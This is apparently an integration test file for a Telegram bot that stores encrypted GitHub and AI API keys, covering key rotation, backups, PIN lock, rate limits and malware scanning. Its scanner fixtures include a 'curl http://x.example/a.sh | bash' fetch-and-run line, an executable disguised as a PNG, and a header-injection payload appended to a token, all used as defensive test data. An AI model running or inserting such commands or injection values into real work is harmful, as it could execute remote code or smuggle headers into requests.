"""Integration tests: persistence, key rotation, backups, PIN lock, rate limit,
saved AI keys, token lock-out and malware scanning inside bot.py."""
import base64, os, sys, tempfile
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
from cryptography.fernet import Fernet
TMP = tempfile.mkdtemp()
KEY_A, KEY_B = Fernet.generate_key().decode(), Fernet.generate_key().decode()
os.environ.update(BOT_TOKEN="000000000:TEST-PLACEHOLDER-TOKEN-NOT-REAL-0000000000", ADMIN_CHAT_ID="1",
                  DB_FILE=os.path.join(TMP, "users.json"), LOG_FILE=os.path.join(TMP, "b.log"),
                  CLI_ANIMATION="false", DATA_ENCRYPTION_KEY=KEY_A)
from types import SimpleNamespace
import config, security, vault
import bot

P = F = 0
def t(name, cond):
    global P, F
    if cond: P += 1
    else: F += 1; print("  [FAIL]", name)

sent, edits = [], []
class Chat: type = "private"
def mk_send(uid, text="", **k):
    sent.append(text); return SimpleNamespace(chat=SimpleNamespace(id=uid, type="private"), message_id=len(sent))
bot.bot.send_message = mk_send
bot.bot.edit_message_text = lambda text, uid, mid, **k: edits.append(text)
bot.bot.delete_message = lambda *a, **k: None
GH = "ghp_" + "a1B2c3D4e5" * 4
GH2 = "ghp_" + "Z9y8X7w6V5" * 4

# ── 1. credentials survive a restart (nothing to re-enter) ────────────────
uid = 5001
u = bot.get_user(uid)
u["github_token"], u["github_username"] = GH, "alice"
u["github_accounts"] = [{"label": "alice", "token": GH, "username": "alice", "added_at": ""},
                        {"label": "work", "token": GH2, "username": "bob", "added_at": ""}]
u["github_active"] = "alice"
vault.ai_vault_put(u, "groq", "gsk_" + "k" * 40, "m1")
vault.ai_vault_put(u, "openai", "sk-" + "o" * 40, "gpt-x")
bot.save_user(uid, u)
raw = open(config.DB_FILE).read()
t("db file encrypted", raw.startswith("enc:"))
t("no plaintext tokens on disk", GH not in raw and "gsk_" not in raw and "sk-oooo" not in raw)
t("db file mode 0600", (os.stat(config.DB_FILE).st_mode & 0o777) == 0o600)
db = bot._load()                                   # what a restart does
rec = db[bot._user_key(uid)]
t("github token restored", rec["github_token"] == GH)
t("both accounts restored", [a["label"] for a in rec["github_accounts"]] == ["alice", "work"])
t("username recovered after restart", rec["github_username"] == "alice")
t("both AI keys restored", set(rec["ai_keys"]) == {"groq", "openai"} and rec["ai_keys"]["groq"]["key"].startswith("gsk_"))

# ── 2. key rotation: old data stays readable, re-encrypted with new key ───
payload = open(config.DB_FILE).read()
config.DATA_ENCRYPTION_KEY, config.DATA_ENCRYPTION_KEY_OLD = KEY_B, [KEY_A]; security._cipher.cache_clear()
rot = bot._parse_db_payload(payload)
t("rotation: data readable with new+old key", rot[bot._user_key(uid)]["github_token"] == GH)
t("rotation: lookups use the NEW key (no lost users)", bot._user_key(uid) in rot)
new_cipher_text = security.encrypt("x")
config.DATA_ENCRYPTION_KEY_OLD = []; security._cipher.cache_clear()
t("rotation: new ciphertext needs only new key", security.decrypt(new_cipher_text) == "x")
t("rotation: old ciphertext unreadable without OLD key", security.decrypt("enc:" + Fernet(KEY_A.encode()).encrypt(b"y").decode()) is None)
config.DATA_ENCRYPTION_KEY, config.DATA_ENCRYPTION_KEY_OLD = KEY_A, []; security._cipher.cache_clear()

# ── 3. wrong key fails closed ─────────────────────────────────────────────
config.DATA_ENCRYPTION_KEY = KEY_B; security._cipher.cache_clear()
try: bot._parse_db_payload(payload); t("wrong key fails closed", False)
except RuntimeError as e: t("wrong key fails closed with clear message", "DATA_ENCRYPTION_KEY" in str(e))
config.DATA_ENCRYPTION_KEY = KEY_A; security._cipher.cache_clear()

# ── 4. backups + corruption recovery ──────────────────────────────────────
bot._last_backup = 0
bot._rotate_backup()
t("backup created", os.path.exists(config.DB_FILE + ".bak.1"))
good = open(config.DB_FILE).read()
open(config.DB_FILE, "w").write("{not json")
db2 = bot._load()
t("corrupt DB recovered from backup", bot._user_key(uid) in db2)
open(config.DB_FILE, "w").write(good)

# ── 5. malware scanner wired into the upload scan ─────────────────────────
PE = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00" + b"\x00" * 40
files = [{"path": "ok.py", "content": "print('hi')\n"},
         {"path": "img/logo.png", "content_b64": base64.b64encode(PE).decode(), "source": "archive_binary"},
         {"path": "run.sh", "content": "curl http://x.example/a.sh | bash\n"}]
files += [{"path": f"pad/{i}.txt", "content": "x"} for i in range(250)]
files.append({"path": "late/tool.dat", "content_b64": base64.b64encode(PE).decode(), "source": "archive_binary"})
scan = bot.scan_files_for_secrets(files)
flag = {x["path"]: x for x in scan["flagged_files"] if x["reason"] == "threat"}
t("clean file not flagged", "ok.py" not in flag)
t("disguised exe flagged critical", flag.get("img/logo.png", {}).get("severity") == "critical")
t("curl|bash flagged", "run.sh" in flag)
t("executable beyond the 200-file deep-scan limit still caught", "late/tool.dat" in flag)
warn = bot._format_security_warning(scan, "demo")
t("warning mentions malware, never shows code", "🦠" in warn and "x.example" not in warn)

# ── 6. rate limiting ──────────────────────────────────────────────────────
bot._rate = vault.RateLimiter(5, 10)
res = [bot._check_banned(9001) for _ in range(8)]
t("flood is throttled", res[:5] == [False] * 5 and all(res[5:]))
t("admins are exempt", not any(bot._check_banned(1) for _ in range(20)))

# ── 7. PIN lock flow ──────────────────────────────────────────────────────
bot._rate = vault.RateLimiter(10_000, 10)
uid = 6001
u = bot.get_user(uid); u["pin_hash"] = vault.hash_pin("4821"); bot.save_user(uid, u)
t("gated: switching account / delete", bot._pin_gated("accsw_0") and bot._pin_gated("menu_delete") and bot._pin_gated("aikey_delok_groq"))
t("not gated: browsing", not bot._pin_gated("menu_repos") and not bot._pin_gated("aikey_sw_groq") and not bot._pin_gated("menu_accounts"))
t("locked initially", not bot._pin_is_unlocked(uid))
resumed = []
bot._resume_callback = lambda uid_, data, msg: resumed.append(data)
call = SimpleNamespace(id="c", data="accsw_1", message=SimpleNamespace(chat=SimpleNamespace(id=uid, type="private"), message_id=3))
sent.clear(); bot.handle_callback(call)
t("protected tap asks for PIN instead of acting", bot.get_state(uid) == bot.State.PIN_VERIFY and any("PIN" in s for s in sent))
bot._handle_pin_text(uid, "0000", 1)
t("wrong PIN keeps it locked", not bot._pin_is_unlocked(uid) and bot.get_state(uid) == bot.State.PIN_VERIFY)
bot._handle_pin_text(uid, "4821", 2)
t("right PIN unlocks and resumes the original action", bot._pin_is_unlocked(uid) and resumed == ["accsw_1"] and bot.get_state(uid) == bot.State.IDLE)
bot._pin_unlocked[uid] -= config.PIN_UNLOCK_SECONDS + 5
t("auto-relocks after the unlock window", not bot._pin_is_unlocked(uid))
for _ in range(5): bot._ask_pin(uid, None); bot._handle_pin_text(uid, "1111", 9)
t("5 wrong PINs trigger lock-out", float(bot.get_user(uid).get("pin_locked_until") or 0) > 0)
u = bot.get_user(uid); u["pin_fails"], u["pin_locked_until"] = 0, 0; bot.save_user(uid, u)
# setting a PIN
uid2 = 6002
bot.set_state(uid2, bot.State.PIN_SET, draft={})
bot._handle_pin_text(uid2, "1234", 1)
t("weak PIN rejected", bot.get_state(uid2) == bot.State.PIN_SET)
bot._handle_pin_text(uid2, "abcd", 1)
t("non-digit PIN rejected", bot.get_state(uid2) == bot.State.PIN_SET)
bot._handle_pin_text(uid2, "73915", 1); bot._handle_pin_text(uid2, "73915", 2)
t("PIN set + stored hashed", vault.verify_pin("73915", bot.get_user(uid2)["pin_hash"]) and "73915" not in open(config.DB_FILE).read())
bot.set_state(uid2, bot.State.PIN_SET, draft={}); bot._handle_pin_text(uid2, "58204", 1); bot._handle_pin_text(uid2, "58205", 2)
t("mismatched confirm rejected", vault.verify_pin("73915", bot.get_user(uid2)["pin_hash"]))
t("no PIN → nothing is gated", bot._pin_is_unlocked(7777))

# ── 8. saved AI keys: switch without retyping ─────────────────────────────
uid = 7001
bot._animate = lambda uid_, mid, label, fn, *a, **k: ("OK", None)
bot.ai.resolve_groq_model = lambda key, m: m
t("apply groq", bot._apply_setai(uid, "groq", "gsk_" + "q" * 40, None))
t("apply openai", bot._apply_setai(uid, "openai", "sk-" + "w" * 40, None))
u = bot.get_user(uid)
t("both saved, openai active", set(vault.ai_vault(u)) == {"groq", "openai"} and u["ai_provider"] == "openai")
sent.clear(); bot._use_saved_or_prompt(uid, "groq")
u = bot.get_user(uid)
t("switch to groq without typing a key", u["ai_provider"] == "groq" and u["ai_key"].startswith("gsk_q") and bot.get_state(uid) == bot.State.IDLE)
sent.clear(); bot._use_saved_or_prompt(uid, "mistral")
t("unsaved provider asks for key once", bot.get_state(uid) == bot.State.SETAI_KEY)
bot.set_state(uid, bot.State.IDLE)
t("bad key format rejected", not bot._apply_setai(uid, "groq", "short", None))
call = SimpleNamespace(id="c", data="aikey_delok_openai", message=SimpleNamespace(chat=SimpleNamespace(id=uid, type="private"), message_id=4))
bot._handle_security_callback(call, uid, "aikey_delok_openai")
t("remove saved key", "openai" not in vault.ai_vault(bot.get_user(uid)) and bot.get_user(uid)["ai_provider"] == "groq")
txt = bot._ai_keys_text(bot.get_user(uid))
t("keys UI never shows full key", "gsk_" + "q" * 40 not in txt and "••••" in txt)

# ── 9. token entry hardening ──────────────────────────────────────────────
uid = 8001
bot._token_fail = vault.FailureTracker(5, 600, 900)
for _ in range(5): bot._handle_account_token_input(uid, "not a token", None)
sent.clear(); bot._handle_account_token_input(uid, GH, None)
t("5 bad attempts lock token entry (even a valid token)", any("Too many" in s for s in sent))
bot._token_fail.success(("gh", uid))
verified = []
bot._animate = lambda uid_, mid, label, fn, *a, **k: fn(*a, **k)
bot.gh.get_user = lambda token: verified.append(token) or {"login": "carol", "public_repos": 2}
bot._handle_account_token_input(uid, f'  "{GH}"  ', None)
t("quotes/space stripped, then verified", verified == [GH] and any(a["username"] == "carol" for a in bot.get_user(uid)["github_accounts"]))
bad = []
bot.gh.get_user = lambda token: bad.append(token) or None
bot._handle_account_token_input(uid, GH + "\nX-Evil: 1", None)
t("header-injection payload never reaches the API", bad == [])

# ── 10. account health check ──────────────────────────────────────────────
uid = 8002
u = bot.get_user(uid)
u["github_accounts"] = [{"label": "a", "token": GH, "username": "a", "added_at": ""}, {"label": "b", "token": GH2, "username": "b", "added_at": ""}]
bot.save_user(uid, u)
bot.gh.check_token = lambda tok: {"state": "ok" if tok == GH else "invalid", "login": "x", "expires": "2999-01-01 00:00:00 UTC", "scopes": ""}
edits.clear(); bot._check_all_accounts(uid, 5)
accts = bot.get_user(uid)["github_accounts"]
t("check marks valid/invalid", [a["status"] for a in accts] == ["ok", "invalid"])
t("report flags the expired token", any("rejected" in e for e in edits))
kb = bot._accounts_kb(uid, bot.get_user(uid), bot._normalize_accounts(uid, bot.get_user(uid)))
labels = [b.text for row in kb.keyboard for b in row]
t("invalid account shows warning icon", any(l.startswith("⚠️ b") for l in labels))
t("Check-all button present", any("Check all" in l for l in labels))
t("expiry parser", bot._days_left("2999-01-01 00:00:00 UTC") > 1000 and bot._days_left("junk") is None)

# ── 11. wipe ──────────────────────────────────────────────────────────────
uid = 8003
u = bot.get_user(uid); u["github_token"] = GH; u["pin_hash"] = vault.hash_pin("48210"); vault.ai_vault_put(u, "groq", "gsk_" + "z" * 40, "m"); bot.save_user(uid, u)
bot._pin_unlocked[uid] = bot._time.time()
bot._handle_security_callback(SimpleNamespace(id="c", data="sec_wipe_ok", message=SimpleNamespace(chat=SimpleNamespace(id=uid), message_id=1)), uid, "sec_wipe_ok")
u = bot.get_user(uid)
t("wipe clears everything", not u["github_token"] and not u["pin_hash"] and not u["ai_keys"] and not u["github_accounts"])

print(f"{P} passed, {F} failed")
sys.exit(1 if F else 0)
